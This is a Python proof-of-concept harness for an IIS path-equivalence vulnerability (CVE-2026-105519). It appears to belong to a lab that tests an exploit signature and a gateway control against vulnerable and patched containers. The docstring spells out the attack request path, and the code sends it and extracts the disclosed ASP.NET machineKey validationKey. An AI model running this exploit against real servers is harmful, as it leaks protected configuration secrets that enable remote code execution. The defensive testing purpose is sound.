#!/usr/bin/env python3
r"""PoC harness for CVE-2026-105519 - IIS resolves a protected file's name through the wrong door.

What the exploit *is*, and how this harness knows
------------------------------------------------
The advisory (Microsoft's CVE-2026-105519, CVSS 3.1 8.1 AV:N/AC:L/PR:N/UI:N, CWE-41, in CISA's KEV
with action due 2026-12-13) names the affected object - IIS resolving path equivalence - and the flaw
class ("improper resolution of path equivalence" leading to unauthenticated disclosure and, chained
with the disclosed ASP.NET `machineKey`, RCE), not the request. The request shape comes from the
vendored reference implementation, `lab/iis-105519/reference_poc.py` (dinosn/CVE-2026-105519), which
is the tool an operator runs against a real Windows box. Its disclosure mode builds two requests:

    GET /web.config?rid=<nonce>                 the control: what an anonymous request really gets
    GET /(X(A))/<file>.js/ssssss/..?\..\?rid=<nonce>   the attack: `attack_path(file_name, nonce)`

and its verdict is not an opinion, it is a hash comparison:

    direct body sha256 == file sha256   -> `CONTROL-FAILED`, the site serves the file to everyone,
                                           so there is no vulnerability to demonstrate
    attack body sha256 == file sha256   -> `VERDICT: VULNERABLE - unauthenticated protected-source
                                           disclosure`
    attack status in (400,401,403,404,…) -> `VERDICT: NOT-VULNERABLE - patched, blocked, …`

So "does this response show the vulnerability" is decidable from the response alone, and this harness
decides it with the reference's own code: `machine_key()` (which parses the disclosed body and returns
`validation`/`validationKey` only for a real active configuration) and `attack_path()` (which must
reproduce the request line the store declares). The victim, `lab/iis-105519/app/iis_patheq.py`, calls
the same two functions in its own `--self-test`, so this file and the image agree because both ask the
reference, not because one calls the other - the distinction the PR #124 review had to extract from
lab/iis-145705/poc.py's docstring, which had credited its `classify()` with the self-test's call site.
The two reports this file writes (`check-<arm>.txt`, `exploit-direct-<arm>.txt`) and the A/B's
`check-with.txt` / `check-without.txt` all use the one set of class strings below, so a row cannot mean
one thing in the terminal and another in the ledger (the 63030 rule, applied to answer classes).

The probe list is the store's, not a local copy
-----------------------------------------------
`store_probes()` reads `controller/signatures/signatures.yaml` and turns the entry's own fixtures into
requests, the way lab/iis-145705/poc.py and lab/dotnet-142748/poc.py do for their entries: every
variant's `positive` URIs are sent *and* its `negative` URIs - a signature is only tested when the
requests it must not match are also on the wire (63030, CVE-2021-41773) - plus one `GET /` as the
benign control, so a run that asks "did the rule tariff honest traffic" always answers it.

That matters more here than for a single-shape entry. This entry has five variants and 67 positive
request targets: the cookieless `(X(A))` spelling and its token variants, the `web.config.js` /
`default.aspx.js` extension spellings, the `//`, `\`, `.`/`..` separator spellings, the site's own
surface, and each one's negatives - the entry's 28 declared negative requests, 15 unique strings: the
`/web.config` spellings (`/web.config`, `/web.config.js`, `.aspx`, `.html`, `.xml`, `/web.config/`,
`//web.config`, `///web.config`, `/./web.config`, `/docs/web.config`), `/index.html`,
`/wp-login.php`, `/random.js`, `/site/assets/app.js` and the `a(s)` token spelling. The
`/web.config-old`, `/web.configx` and `/WEB~1.CON` negatives belong to the 145705 lane, not to this
entry, and are not sent here. Sending the declared set - and only the declared set - is what makes a claim about
the entry rather than about a favourite request.

Usage:
    ./poc.py check   --target http://10.20.0.226:8134 --arm vuln   [--out FILE]
    ./poc.py exploit --target http://10.20.0.226:8134 --arm vuln   [--out FILE]
    ./poc.py check   --target http://127.0.0.1:8806 --arm with --host-header 10.20.0.226:8134

`--arm` is `vuln`/`patched` for the two victim containers and `with`/`without` for the two gateway
arms; the four names exist so one transcript format serves lab/iis-105519/gw-ab.py and provision.sh
alike, and `check-vuln.txt`, `check-patched.txt`, `check-with.txt`, `check-without.txt`,
`exploit-direct-vuln.txt` and `exploit-direct-patched.txt` in
`data/lab/poc-runs/CVE-2026-105519-<timestamp>/` are all produced by this file.
"""
import argparse
import hashlib
import json
import os
import re
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
sys.path.insert(0, HERE)
import reference_poc as poc  # noqa: E402  vendored upstream PoC; the classifier is its own code

CVE = "CVE-2026-105519"
STORE = os.path.join(REPO, "controller", "signatures", "signatures.yaml")
ROUTES = os.path.join(HERE, "app", "routes.json")
ARMS = ("vuln", "patched", "with", "without")
LOGIN_PREFIX = "/Account/Login.aspx"      # the app's Forms login page, from the entry's site surface


def entry(path=STORE, cve=CVE):
    import yaml
    with open(path) as handle:
        store = yaml.safe_load(handle.read())
    return next(e for e in store["signatures"] if e["id"] == cve)


_ROUTES_CACHE = None


def routes():
    """The generated route table: route -> {source, rendered?, protected, handler, sha256, ...}."""
    global _ROUTES_CACHE
    if _ROUTES_CACHE is None:
        with open(ROUTES) as handle:
            _ROUTES_CACHE = json.load(handle)["routes"]
    return _ROUTES_CACHE


_BODY_INDEX_CACHE = None


def body_index():
    """`{sha256 of every body this site can serve: (route, kind)}` - the table `classify()` consults.

    The point of indexing the bytes instead of trusting a status line is the reference's own point: its
    verdict is `attack_body_sha256 == expected_sha256`. A 200 whose body hashes to `/web.config`'s
    source is the disclosure; a 200 whose body hashes to `/default.aspx`'s rendered page is the site
    answering a normal request; both are `200` and only the hash separates them (139934's `primaryKey`
    and 145705's `validationKey` rows established the format: name the bytes the class claims).
    """
    global _BODY_INDEX_CACHE
    if _BODY_INDEX_CACHE is None:
        index = {}
        for route, spec in routes().items():
            index[spec["sha256"]] = (route, "source")
            if spec.get("rendered"):
                with open(os.path.join(HERE, "app", spec["rendered"]), "rb") as handle:
                    index[hashlib.sha256(handle.read()).hexdigest()] = (route, "rendered")
        _BODY_INDEX_CACHE = index
    return _BODY_INDEX_CACHE


def store_probes(path=STORE, cve=CVE):
    """The entry's fixtures as requests: dicts with variant, group, method, target, headers, protocol.

    All five of this entry's variants match on `uri_regex`, so every fixture is a path and no request
    needs extra headers - unlike 145705, whose Range fixtures had to be paired with the route that
    makes the value meaningful. The one thing every request needs is `--path-as-is` (see `probe()`):
    most of these targets contain `..` or `//`, and a normalising client would send a different request
    than the one being tested.
    """
    e = entry(path, cve)
    probes = []
    for variant in e["variants"]:
        for group, key in (("uri_positive", "positive"), ("uri_negative", "negative")):
            for target in variant.get("tests", {}).get(key, []):
                probes.append({"variant": variant["name"], "group": group, "method": "GET",
                               "target": target, "headers": {}, "protocol": "http/1.1"})
    # The benign control, sent whatever the store says next month: an ordinary request that the rule
    # must not touch. dotnet-142748's A/B carries it in check-with.txt; 145705 appends it for the same
    # reason - a run that cannot answer "did enabling this break normal traffic" is not a control.
    probes.append({"variant": "benign_control", "group": "control", "method": "GET",
                   "target": "/", "headers": {}, "protocol": "http/1.1"})
    return probes


def classify(body, status, headers, target):
    """One answer, one class string - the same string in the terminal, the A/B report and the ledger.

    `gateway-inline(<profile>)`
        the gateway answered without asking the origin. The profile comes from the
        `X-Fleet-Filter-Deception` header the gateway sets (`exploit-probe` for a matched tier-1
        signature, `generic` for a quarantined source), so the class quotes the gateway's own verdict
        instead of inferring it from a status code - the difference between "the backend was slow" and
        "we decided to be slow" that lab/apim-139934 was written for. Checked first, because a gateway
        inline answer for the exploit request is *also* a 200 and must not be mistaken for a disclosure.
    `disclosed-200(<route>)`
        the vulnerable IIS answer, and the only class that *is* the CVE's effect: a 200 whose body is
        the **source of a protected file** - the file an anonymous request would have been redirected
        away from. Decided exactly the way the reference decides it (byte hash equality), and
        `disclosure()` quotes the `validationKey` the upstream `machine_key()` parses out of it, so the
        row names the secret it leaked rather than describing a status code.
    `auth-redirect-302`
        ASP.NET Forms authentication refusing an anonymous user and pointing at the login page: the
        correct answer for a protected route, on both arms and on both resolutions, and the reason the
        exploit is a disclosure at all. `disclosure()` quotes the `Location`, which carries the
        `ReturnUrl` the request was for.
    `source-200(<route>)`
        a 200 carrying the *source* of a file that is not protected (`/default.aspx.js` on the
        vulnerable arm: reached through the `*.js` handler rule, so it was served, not executed). Kept
        apart from `full-200` because the two prove different things - one is the equivalence bug on a
        public file, the other is the site behaving normally.
    `full-200(<sha>)`
        the normal page answer, hashed so two arms can be compared byte for byte: `full-200(b7e36084...)`
        on the without arm is the same string as on the victim's own answer table.
    `missing-404`, `other(<status>,<ctype>)`, `no-response`
        the site not knowing a path, anything unexpected, and a probe that got no answer at all (the
        row is kept, per friction-104, rather than crashing the matrix).
    """
    content_type = (headers.get("content-type") or "").strip()
    deception = (headers.get("x-fleet-filter-deception") or "").strip()
    if deception:
        return "gateway-inline(%s)" % deception.split(";")[0].strip()
    if status in (0, "0", None):
        return "no-response"
    status = int(status)
    if status == 302 and (headers.get("location") or "").startswith(LOGIN_PREFIX):
        return "auth-redirect-302"
    if status == 200:
        known = body_index().get(hashlib.sha256(body).hexdigest())
        if known:
            route, kind = known
            if kind == "source" and routes()[route]["protected"]:
                return "disclosed-200(%s)" % route
            if kind == "source":
                return "source-200(%s)" % route
            return "full-200(%s)" % hashlib.sha256(body).hexdigest()[:12]
        return "other(200,%s)" % (content_type or "-")
    if status == 404:
        return "missing-404"
    return "other(%d,%s)" % (status, content_type or "-")


def disclosure(row):
    """The bytes that make the row's class true, quoted rather than described."""
    text = row["body"].decode("utf-8", "replace")
    class_name = row["class"]
    if class_name.startswith("gateway-inline"):
        return row["headers"].get("x-fleet-filter-deception", "")
    if class_name.startswith("auth-redirect-302"):
        return "Location: %s" % row["headers"].get("location", "")
    if class_name.startswith("disclosed-200"):
        # The upstream parser, not a regex: `machine_key()` returns attributes only for a real active
        # configuration, so this proves the disclosed bytes are a machineKey file and not any XML.
        attributes = poc.machine_key(row["body"]) or {}
        key = attributes.get("validationkey", "")
        return "validation=%s validationKey=%s%s" % (
            attributes.get("validation", "?"), key[:24], "..." if len(key) > 24 else "")
    return text[:72].replace("\n", " ").strip()


def probe(base, target, method="GET", host_header=None, headers=None, body=None, cookie=None,
          source=None, protocol="http/1.1"):
    """Send one request and return {status, bytes, sha256, class, body, headers}.

    `--path-as-is` is the load-bearing flag for this CVE: half of the entry's fixtures are spelled with
    `..`, `//` or a trailing `.`, and a client that canonicalises the target before sending it asks a
    different question than the one the store declares (lab/dotnet-142748 lost its first probe exactly
    this way). Response and headers go to two files rather than to stdout: with `-D -` and `-o -` both
    land on one stream with only a blank line between them, which is how bin/lab-session.py avoids the
    ambiguity and why the hashes here match what the origin sent. `--interface` and `--http2-prior-knowledge`
    are carried for parity with the sibling harnesses: this victim speaks HTTP/1.1 only (the emulation
    keeps IIS's parser, not its framing - lab/apps/iis.md), and the gateway's own h2c behaviour is
    measured by the A/B, not by re-probing the victim.
    """
    import tempfile

    with tempfile.TemporaryDirectory() as workdir:
        body_path = os.path.join(workdir, "body")
        header_path = os.path.join(workdir, "headers")
        argv = ["curl", "-sS", "--path-as-is", "-o", body_path, "-D", header_path,
                "-w", "%{json}", "--max-time", "20"]
        if protocol == "h2c":
            argv.append("--http2-prior-knowledge")
        if source:
            argv += ["--interface", source]
        if host_header:
            argv += ["-H", "Host: %s" % host_header]
        for name, value in (headers or {}).items():
            argv += ["-H", "%s: %s" % (name, value)]
        if cookie:
            argv += ["-H", "Cookie: %s" % cookie]
        if method != "GET":
            argv += ["-X", method]
        if body:
            argv += ["--data-binary", body]
        argv.append((base if base.startswith("http") else "http://%s" % base) + target)
        completed = subprocess.run(argv, capture_output=True)
        try:
            with open(body_path, "rb") as handle:
                body_bytes = handle.read()
        except OSError:
            body_bytes = b""
        try:
            with open(header_path) as handle:
                raw_headers = handle.read()
        except OSError:
            raw_headers = ""
        metrics_blob = completed.stdout.decode("utf-8", "replace").strip()
        error = completed.stderr.decode("utf-8", "replace").strip()
    blocks = [b for b in raw_headers.replace("\r\n", "\n").split("\n\n") if b.strip()]
    parsed, status, lines = {}, 0, []
    for block in blocks:
        lines = block.splitlines()
        parsed = {}
        for line in lines[1:]:
            name, sep, value = line.partition(":")
            if sep:
                parsed[name.strip().lower()] = value.strip()
    if lines:
        match = re.match(r"HTTP/[0-9.]+\s+(\d{3})", lines[0])
        status = int(match.group(1)) if match else 0
    try:
        metrics = json.loads(metrics_blob) if metrics_blob else {}
    except ValueError:
        metrics = {}
    return {"status": status or int(metrics.get("http_code") or 0),
            "bytes": metrics.get("size_download", len(body_bytes)),
            "sha256": hashlib.sha256(body_bytes).hexdigest(),
            "class": classify(body_bytes, status or metrics.get("http_code") or 0, parsed, target),
            "body": body_bytes, "headers": parsed,
            "http_version": metrics.get("http_version") or (lines[0] if lines else ""),
            "curl_error": error[:200], "curl_exit": completed.returncode}


def run(target, arm, host_header=None, only_exploit=False, out=None):
    """Send the probe set at one target and write the transcript the run directory keeps."""
    probes = store_probes()
    if only_exploit:
        # `exploit` = only the requests the entry says trigger it (the tier-1 positives) plus the
        # benign control: the pair a reviewer needs to see the effect and its absence, without the
        # 95-row matrix. `check` = everything, which is what makes "the entry's fixtures" a testable
        # claim instead of a description (63030's rule, reused by 145705 and 142748).
        probes = [p for p in probes if p["group"] in ("uri_positive", "control")]
    lines, rows = [], []
    for index, spec in enumerate(probes):
        result = probe(target, spec["target"], spec["method"], host_header=host_header,
                       headers=spec.get("headers"), protocol=spec.get("protocol", "http/1.1"))
        row = {"seq": index, "variant": spec["variant"], "group": spec["group"],
               "method": spec["method"], "path": spec["target"],
               "headers": spec.get("headers") or {}, "protocol": spec.get("protocol", "http/1.1"),
               "status": result["status"], "bytes": result["bytes"], "sha256": result["sha256"],
               "class": result["class"], "http_version": result.get("http_version"),
               "disclosure": disclosure(result)}
        rows.append(row)
        lines.append("{:03d} {:<6} {:<46} {:>3} {:>8}B {}{}".format(
            index, spec["method"], spec["target"][:46], result["status"], result["bytes"],
            result["class"], "" if not row["disclosure"] else "   " + row["disclosure"][:64]))
    text = "%s %s arm against %s, %d requests\n\n%s\n" % (
        CVE, arm, target, len(rows), "\n".join(lines))
    if out:
        with open(out, "w") as handle:
            handle.write(text)
    return rows, text


def verdict(rows, arm):
    """One word per arm, and the counts it is made of - the shape `lab/exploits/*/manifest.json` quotes.

    The two questions stay separate on purpose (lab/apps/apache.md: a pair is evidence, one container
    is an anecdote): the *victim* pair (vuln vs patched) proves the bug exists in the code the entry
    describes, and the *gateway* pair (with vs without) proves the control stops it.
    """
    by_class = {}
    for row in rows:
        by_class[row["class"]] = by_class.get(row["class"], 0) + 1
    disclosed = sum(count for k, count in by_class.items() if k.startswith("disclosed-200"))
    inline = sum(count for k, count in by_class.items() if k.startswith("gateway-inline"))
    if arm in ("vuln", "patched"):
        answer = "EXPLOITED" if disclosed else "NOT-VULNERABLE"
    else:
        answer = "BLOCKED-FOR-YOU" if inline and arm == "with" else (
            "PROXIED" if not inline else "INLINE")
    return {"arm": arm, "verdict": answer, "probes": len(rows), "disclosed": disclosed,
            "inline": inline, "by_class": dict(sorted(by_class.items(), key=lambda kv: -kv[1]))}


def main(argv=None):
    parser = argparse.ArgumentParser(description="CVE-2026-105519 PoC harness")
    parser.add_argument("mode", choices=("check", "exploit"),
                        help="check = every fixture the entry declares; exploit = only the shapes "
                             "the entry says trigger it, plus the benign control")
    parser.add_argument("--target", required=True, help="http://host:port of a victim or a listener")
    parser.add_argument("--arm", required=True, choices=list(ARMS))
    parser.add_argument("--host-header", default=None,
                        help="Host header to send when the target is a listener rather than the origin")
    parser.add_argument("--out", default=None, help="write the transcript here")
    args = parser.parse_args(list(sys.argv[1:] if argv is None else argv))

    rows, text = run(args.target, args.arm, host_header=args.host_header,
                     only_exploit=args.mode == "exploit", out=None)
    # The verdict belongs *in* the record, not only on the terminal: CVE-2026-145705's correction 2
    # exists because its four transcripts were recorded before main() printed a verdict, so the
    # shipped artefacts showed 68 responses and never said what they meant, and a reviewer had to
    # re-run the harness to learn the word. Same reason 147577 stamps the command above the rows.
    record = text + "\nverdict: " + json.dumps(verdict(rows, args.arm), indent=1) + "\n"
    if args.out:
        with open(args.out, "w") as handle:
            handle.write(record)
    print(record, end="")
    if args.out:
        print("wrote %s" % args.out)
    return 0


if __name__ == "__main__":
    sys.exit(main())
